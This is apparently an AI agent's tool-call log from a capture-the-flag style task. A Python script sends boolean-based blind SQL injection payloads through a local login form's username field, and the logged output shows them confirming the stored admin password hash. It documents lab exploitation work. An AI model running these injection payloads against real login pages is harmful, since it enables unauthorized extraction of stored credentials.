# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Call ID**: 3Mq1gITYyxBH96mSLdRXAsGkVCt
- **Identifier**: verify_hash_literal

## Parameters

### Parsed Parameters (YAML)

``````````yaml
accepted-exit-codes: "0"
accepted_exit_codes: ""
command: |-
    python3 - <<'EOF'
    import urllib.request, urllib.parse

    def q(payload):
        data=urllib.parse.urlencode({'username':payload,'password':'xAAAAAAAA','submit':'submit'}).encode()
        return 'password' in urllib.request.urlopen(urllib.request.Request('http://127.0.0.1:32827/index.php',data=data),timeout=10).read().decode()

    # 复核存储哈希字面值
    print('hash literal match:', q("admin' AND password='7d39307ae824e70052c0aa16816a9b16' AND '1'='1"))
    print('hash first char 7:', q("admin' AND SUBSTRING(password,1,1)='7' AND '1'='1"))
    print('hash is 32 hex:', q("admin' AND password REGEXP '^[0-9a-f]{32}$' AND '1'='1"))
    EOF
runtime_id: b0d5dfdd-d355-40ed-86d6-c733257b21ba
shell: ""
timeout: 60
``````````

## Execution Result Preview

``````````
RESULT:
{
  "accepted_exit_codes": [
    0
  ],
  "duration_ms": 109,
  "exit_code": 0,
  "exit_code_accepted": true,
  "exit_code_available": true,
  "process_completed": true,
  "process_started": true,
  "shell": "bash",
  "termination_reason": "exit",
  "timed_out": false
}

OBSERVATIONS:
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 60 seconds timeout
[info] Stdout(stream):
hash literal match: True
hash first char 7: True
hash is 32 hex: True

[info] Process observation complete in 109ms: exit_code=0, exit_code_available=true, accepted=true, timed_out=false


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/123_bash_verify_hash_literal/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/123_bash_verify_hash_literal/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/123_bash_verify_hash_literal/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/123_bash_verify_hash_literal/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/123_bash_verify_hash_literal/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/123_bash_verify_hash_literal/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/123_bash_verify_hash_literal/manifest.json)
